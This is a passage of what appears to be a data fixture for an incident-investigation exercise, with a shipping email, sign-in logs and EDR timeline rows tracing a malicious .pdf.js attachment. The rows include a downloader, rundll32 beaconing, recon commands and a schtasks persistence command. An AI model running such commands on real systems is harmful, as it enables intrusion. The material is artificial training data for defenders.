 CIP:198.51.100.222;CTRY:DK;LANG:en;SCL:1;SRV:;IPV:NLI;SFV:NSPM;H:mail.nordhavn-shipping.dk;PTR:mail.nordhavn-shipping.dk;CAT:NONE;SFS:(13230040)(82310400026)(376014);DIR:INB;
X-MS-Exchange-CrossTenant-Id: 683ddea5-e6b8-46d7-8a79-0261b69d996a`,
          body:
            "Dear Torben,\n\nContainer NHSU 4502914 (booking 49203) is on vessel NORDIC TERN, ETA Hamburg 23 November. The arrival notice is attached.\n\n" +
            "Med venlig hilsen / Kind regards,\nMarta Lindholm, Export Coordinator, Nordhavn Shipping A/S, Esbjerg, Denmark\n\nAttachment: Arrival_notice_49203.pdf (96 KB)",
        },
      ],
    },
    signInLog: {
      source: "Microsoft Entra ID sign-in logs (interactive and non-interactive), t.ahlgrimm and j.ostendorf, to 09:52",
      tz: "CET (UTC+1)",
      rows: [
        { spot: "e5", time: "2026-12-04 07:49:55", user: "t.ahlgrimm@elbquai-spedition.de", app: "Microsoft Office", resource: "Office 365 Exchange Online", eventType: "Non-interactive user sign-in", outcome: "Success; MFA requirement satisfied by claim in the token", clientIp: "192.0.2.57", userAgent: "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.18129; Pro)", asn: "AS64583 (Hansenetz Fiber GmbH)", location: "Hamburg, DE", details: "Device: EQ-NB-0418 (Microsoft Entra joined, compliant)" },
        { spot: "e6", time: "2026-12-07 07:55:03", user: "t.ahlgrimm@elbquai-spedition.de", app: "Microsoft Office", resource: "Office 365 Exchange Online", eventType: "Non-interactive user sign-in", outcome: "Success; MFA requirement satisfied by claim in the token", clientIp: "192.0.2.57", userAgent: "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.18129; Pro)", asn: "AS64583 (Hansenetz Fiber GmbH)", location: "Hamburg, DE", details: "Device: EQ-NB-0418 (Microsoft Entra joined, compliant)" },
        { spot: "e15", time: "2026-12-08 07:46:31", user: "j.ostendorf@elbquai-spedition.de", app: "Microsoft Office", resource: "Office 365 Exchange Online", eventType: "Non-interactive user sign-in", outcome: "Success; MFA requirement satisfied by claim in the token", clientIp: "192.0.2.57", userAgent: "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.18129; Pro)", asn: "AS64583 (Hansenetz Fiber GmbH)", location: "Hamburg, DE", details: "Device: EQ-NB-0377 (Microsoft Entra joined, compliant)" },
        { spot: "e7", time: "2026-12-08 07:58:12", user: "t.ahlgrimm@elbquai-spedition.de", app: "Microsoft Office", resource: "Office 365 Exchange Online", eventType: "Non-interactive user sign-in", outcome: "Success; MFA requirement satisfied by claim in the token", clientIp: "192.0.2.57", userAgent: "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.18129; Pro)", asn: "AS64583 (Hansenetz Fiber GmbH)", location: "Hamburg, DE", details: "Device: EQ-NB-0418 (Microsoft Entra joined, compliant)" },
        { spot: "e49", time: "2026-12-08 09:39:44", user: "j.ostendorf@elbquai-spedition.de", app: "Microsoft Teams", resource: "Microsoft Teams Services", eventType: "Non-interactive user sign-in", outcome: "Success; MFA requirement satisfied by claim in the token", clientIp: "192.0.2.57", userAgent: TEAMS_UA, asn: "AS64583 (Hansenetz Fiber GmbH)", location: "Hamburg, DE", details: "Device: EQ-NB-0377 (Microsoft Entra joined, compliant)" },
        { spot: "e50", time: "2026-12-08 09:48:27", user: "j.ostendorf@elbquai-spedition.de", app: "Microsoft Office", resource: "Office 365 Exchange Online", eventType: "Non-interactive user sign-in", outcome: "Success; MFA requirement satisfied by claim in the token", clientIp: "192.0.2.57", userAgent: "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.18129; Pro)", asn: "AS64583 (Hansenetz Fiber GmbH)", location: "Hamburg, DE", details: "Device: EQ-NB-0377 (Microsoft Entra joined, compliant)" },
      ],
    },
    endpointEvents: {
      source: "EDR device timelines (EQ-NB-0418, EQ-NB-0377); repeat connections of one process to one address are folded into their first row",
      tz: "CET (UTC+1)",
      rows: [
        { spot: "e16", time: "2026-12-08 07:45:58", host: "EQ-NB-0377", user: "j.ostendorf", kind: "process", action: "ProcessCreated", process: "OUTLOOK.EXE", parent: "explorer.exe", commandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"" },
        { spot: "e8", time: "2026-12-08 07:56:48", host: "EQ-NB-0418", user: "t.ahlgrimm", kind: "process", action: "ProcessCreated", process: "OUTLOOK.EXE", parent: "explorer.exe", commandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE\"" },
        { spot: "e9", time: "2026-12-08 08:41:10", host: "EQ-NB-0418", user: "t.ahlgrimm", kind: "file", action: "FileCreated", process: "OUTLOOK.EXE", path: "C:\\Users\\t.ahlgrimm\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\K3V9QX2M\\Lieferavis_KW50.pdf", sha256: "f4de16ee54bfa1c2bc84c8eebc31156e63b5858ddc71f834fe34fbf1afd0c7ff" },
        { spot: "e10", time: "2026-12-08 08:41:11", host: "EQ-NB-0418", user: "t.ahlgrimm", kind: "process", action: "ProcessCreated", process: "msedge.exe", parent: "OUTLOOK.EXE", commandLine: "\"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\" --single-argument C:\\Users\\t.ahlgrimm\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\K3V9QX2M\\Lieferavis_KW50.pdf" },
        { spot: "e11", time: "2026-12-08 09:33:40", host: "EQ-NB-0418", user: "t.ahlgrimm", kind: "process", action: "ProcessCreated", process: "EXCEL.EXE", parent: "explorer.exe", commandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE\" \"C:\\Users\\t.ahlgrimm\\Documents\\Dispo\\Abholung KW50.xlsx\"" },
        { spot: "e17", time: "2026-12-08 09:33:52", host: "EQ-NB-0377", user: "j.ostendorf", kind: "file", action: "FileCreated", process: "OUTLOOK.EXE", path: "C:\\Users\\j.ostendorf\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\R7D2MW4P\\Booking_48817_docs.zip", sha256: "c88555ff479ce7ef2c75a46a279615fb0fe2e65e7b1d7637408ce293ae95ad77" },
        { spot: "e18", time: "2026-12-08 09:34:09", host: "EQ-NB-0377", user: "j.ostendorf", kind: "file", action: "FileCreated", process: "explorer.exe", path: "C:\\Users\\j.ostendorf\\AppData\\Local\\Temp\\Temp1_Booking_48817_docs.zip\\Booking_48817_docs.pdf.js", sha256: "2570e299de2034d5548944205430095eae42b22f9c74612544df9dc7afb323a3" },
        { spot: "e19", time: "2026-12-08 09:34:09", host: "EQ-NB-0377", user: "j.ostendorf", kind: "process", action: "ProcessCreated", process: "wscript.exe", parent: "explorer.exe", commandLine: "\"C:\\Windows\\System32\\WScript.exe\" \"C:\\Users\\j.ostendorf\\AppData\\Local\\Temp\\Temp1_Booking_48817_docs.zip\\Booking_48817_docs.pdf.js\"" },
        { spot: "e20", time: "2026-12-08 09:34:11", host: "EQ-NB-0377", user: "j.ostendorf", kind: "network", action: "ConnectionSuccess", process: "wscript.exe", remote: "203.0.113.86:80" },
        { spot: "e21", time: "2026-12-08 09:34:12", host: "EQ-NB-0377", user: "j.ostendorf", kind: "file", action: "FileCreated", process: "wscript.exe", path: "C:\\Users\\j.ostendorf\\AppData\\Local\\Temp\\q8.dat", sha256: "e8345de597640b8406ebb261bf4b9756c0c412f3189d172ef41783305b10b9c6" },
        { spot: "e22", time: "2026-12-08 09:34:14", host: "EQ-NB-0377", user: "j.ostendorf", kind: "process", action: "ProcessCreated", process: "rundll32.exe", parent: "wscript.exe", commandLine: "\"C:\\Windows\\System32\\rundll32.exe\" C:\\Users\\j.ostendorf\\AppData\\Local\\Temp\\q8.dat,DllRegisterServer" },
        { spot: "e23", time: "2026-12-08 09:34:16", host: "EQ-NB-0377", user: "j.ostendorf", kind: "network", action: "ConnectionSuccess", process: "rundll32.exe", remote: "203.0.113.87:2222" },
        { spot: "e24", time: "2026-12-08 09:35:17", host: "EQ-NB-0377", user: "j.ostendorf", kind: "network", action: "ConnectionSuccess", process: "rundll32.exe", remote: "203.0.113.87:2222" },
        { spot: "e25", time: "2026-12-08 09:36:18", host: "EQ-NB-0377", user: "j.ostendorf", kind: "network", action: "ConnectionSuccess", process: "rundll32.exe", remote: "203.0.113.87:2222" },
        { spot: "e26", time: "2026-12-08 09:36:41", host: "EQ-NB-0377", user: "j.ostendorf", kind: "process", action: "ProcessCreated", process: "whoami.exe", parent: "rundll32.exe", commandLine: "\"C:\\Windows\\System32\\whoami.exe\" /all" },
        { spot: "e27", time: "2026-12-08 09:36:43", host: "EQ-NB-0377", user: "j.ostendorf", kind: "process", action: "ProcessCreated", process: "ipconfig.exe", parent: "rundll32.exe", commandLine: "\"C:\\Windows\\System32\\ipconfig.exe\" /all" },
        { spot: "e28", time: "2026-12-08 09:36:46", host: "EQ-NB-0377", user: "j.ostendorf", kind: "process", action: "ProcessCreated", process: "nltest.exe", parent: "rundll32.exe", commandLine: "\"C:\\Windows\\System32\\nltest.exe\" /domain_trusts /all_trusts" },
        { spot: "e29", time: "2026-12-08 09:36:50", host: "EQ-NB-0377", user: "j.ostendorf", kind: "process", action: "ProcessCreated", process: "net.exe", parent: "rundll32.exe", commandLine: "\"C:\\Windows\\System32\\net.exe\" view /all" },
        { spot: "e30", time: "2026-12-08 09:37:19", host: "EQ-NB-0377", user: "j.ostendorf", kind: "network", action: "ConnectionSuccess", process: "rundll32.exe", remote: "203.0.113.87:2222" },
        { spot: "e31", time: "2026-12-08 09:37:58", host: "EQ-NB-0377", user: "j.ostendorf", kind: "file", action: "FileCreated", process: "rundll32.exe", path: "C:\\Users\\j.ostendorf\\AppData\\Roaming\\Nvqdxe\\Nvqdxe.dll", sha256: "e8345de597640b8406ebb261bf4b9756c0c412f3189d172ef41783305b10b9c6" },
        { spot: "e32", time: "2026-12-08 09:38:02", host: "EQ-NB-0377", user: "j.ostendorf", kind: "process", action: "ProcessCreated", process: "schtasks.exe", parent: "rundll32.exe", commandLine: "\"C:\\Windows\\System32\\schtasks.exe\" /Create /F /TN \"Nvqdxe\" /TR \"rundll32.exe C:\\Users\\j.ostendorf\\AppData\\Roaming\\Nvqdxe\\Nvqdxe.dll,DllRegisterServer\" /SC MINUTE /MO 30" },
        { spot: "e33", time: "2026-12-08 09:38:02", host: "EQ-NB-0377", user: "SYSTEM", kind: "file", action: "FileCreated", process: "svchost.exe", path: "C:\\Windows\\System32\\Tasks\\Nvqdxe" },
        { spot: "e34", time: "2026-12-08 09:38:20", host: "EQ-NB-0377", user: "j.ostendorf", kind: "network", action: "ConnectionSuccess", process: "rundll32.exe", remote: "203.0.113.87:2222" },
        { spot: "e47", time: "2026-12-08 09:51:33", host: "EQ-NB-0377", user: "j.ostendorf", kind: "network", action: "ConnectionSuccess", process: "rundll32.exe", remote: "203.0.113.87:2222" },
        { spot: "e12", time: "2026-12-08 09:52:19", host: "EQ-NB-0418", user: "t.ahlgrimm", kind: "file", action: "FileModified", process: "EXCEL.EXE", path: "C:\\Users\\t.ahlgrimm\\Documents\\Dispo\\Abholung KW50.xlsx" },
      ],
    },
  },
};
